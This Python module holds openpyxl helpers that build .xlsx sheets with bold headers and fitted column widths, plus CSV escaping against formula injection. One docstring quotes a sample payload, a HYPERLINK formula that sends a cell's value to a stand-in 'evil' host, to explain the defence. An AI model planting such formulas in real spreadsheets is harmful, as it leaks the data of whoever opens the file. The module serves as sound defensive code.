"""
Small helpers to write .xlsx files (openpyxl): one call per sheet, a bold
header, widths that fit the content, and the bytes to send or store.
"""
from io import BytesIO

from openpyxl import Workbook
from openpyxl.cell.cell import ILLEGAL_CHARACTERS_RE
from openpyxl.styles import Alignment, Font, PatternFill
from openpyxl.utils import get_column_letter

XLSX = "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet"
HEADER_FILL = PatternFill("solid", fgColor="E8EEFC")


def _put(ws, row: int, column: int, value):
    """A cell holding `value` as data. openpyxl turns any text starting with "=" into a
    live formula, so a name such as =HYPERLINK("https://evil/?"&B2,"Open") typed by a user
    would run in HR's Excel (formula injection, Stage 3). Text always stays text here."""
    if isinstance(value, str):
        value = ILLEGAL_CHARACTERS_RE.sub("", value)       # control characters Excel refuses
    cell = ws.cell(row=row, column=column, value=value)
    if isinstance(value, str) and cell.data_type == "f":
        cell.data_type = "s"
    return cell


FORMULA_START = ("=", "+", "-", "@", chr(9), chr(13))     # chr(9) tab, chr(13) carriage return


def csv_safe(value):
    """For CSV files opened in Excel: text starting with = + - @ (or a tab / CR) gets a
    leading apostrophe, so it is shown, not run as a formula. Numbers are untouched."""
    if isinstance(value, str) and value[:1] in FORMULA_START:
        return "'" + value
    return value


class Book:
    def __init__(self):
        self.wb = Workbook()
        self._first = True

    def sheet(self, title: str, headers: list[str], rows: list[list], note: str | None = None):
        ws = self.wb.active if self._first else self.wb.create_sheet()
        self._first = False
        ws.title = title[:31]
        start = 1
        if note:
            _put(ws, 1, 1, note).font = Font(italic=True, color="555555")
            start = 3
        for c, h in enumerate(headers, 1):
            cell = _put(ws, start, c, h)
            cell.font, cell.fill = Font(bold=True), HEADER_FILL
            cell.alignment = Alignment(vertical="center")
        for r, row in enumerate(rows, start + 1):
            for c, v in enumerate(row, 1):
                _put(ws, r, c, v)
        ws.freeze_panes = ws.cell(row=start + 1, column=1)
        for c, h in enumerate(headers, 1):
            width = max([len(str(h))] + [len(str(row[c - 1])) for row in rows[:500] if c - 1 < len(row)]) + 2
            ws.column_dimensions[get_column_letter(c)].width = min(max(width, 8), 60)
        return ws

    def bytes(self) -> bytes:
        out = BytesIO()
        self.wb.save(out)
        return out.getvalue()
